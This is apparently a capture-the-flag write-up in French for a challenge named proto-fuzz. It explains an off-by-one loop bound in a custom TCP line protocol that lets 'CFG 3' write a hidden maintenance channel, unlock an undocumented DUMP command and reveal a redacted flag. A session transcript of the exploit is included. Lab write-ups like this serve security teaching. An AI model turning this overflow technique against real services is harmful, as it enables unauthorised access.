## proto-fuzz (FZLP/1) — off-by-one sur la boucle d'entrées de CFG

**Flag : `NCTF{REDACTED}`**

### Protocole
`FZLP/1` est un protocole de lignes sur TCP (TLS obligatoire : `ncat --ssl <host> 1337`). Verbes documentés : `PING`, `STAT`, `HELP`, `CFG <n>`. 3 canaux provisionnables (0,1,2), chacun un octet. `STAT` affiche un `mask` dont le bit *k* vaut 1 si le canal *k* est non nul, plus `reserved_admin_ch=0x07`.

### Vulnérabilité (off-by-one)
`PROTOCOL.md` dit que `CFG <n>` lit `<n>` lignes d'entrée (plage valide 0..3), mais laisse un TODO : « Double check the entry loop bound before shipping ». Le `session.log` révèle le bug : l'opérateur tape `CFG 1`, une entrée `01`, puis `STAT` — et `STAT` est consommé comme 2e entrée (le `OK mask=0x01` n'apparaît qu'après). La boucle est donc `k <= n` : **`CFG n` lit `n+1` entrées**, l'entrée *k* écrivant le canal *k*.

Le canal 3 est le canal de **maintenance caché** (`reserved_admin_ch=0x07`), retiré des docs et supposé inatteignable. `CFG 3` lit les entrées 0..3 ; l'entrée 3 écrit le canal 3 → arme la maintenance → déverrouille la commande non documentée `DUMP`.

### Exploitation
```
< FZLP/1 ready
> CFG 3
> 00
> 00
> 00
> 07
< OK mask=0x08 MAINT-ARMED (see HELP)
> STAT
< STAT ch0=00 ch1=00 ch2=00 mask=0x08 reserved_admin_ch=0x07
> DUMP
< MAINT ok; flag follows
< NCTF{REDACTED}
```
`mask=0x08` (bit 3) confirme l'écriture du canal 3 caché. Un octet non nul suffit sur l'entrée 3 ; `0x07` choisi pour matcher `reserved_admin_ch`.

### Script
Voir `solve.py` (socket TLS Python, envoi des lignes `CFG 3 / 00 / 00 / 00 / 07` puis `DUMP`).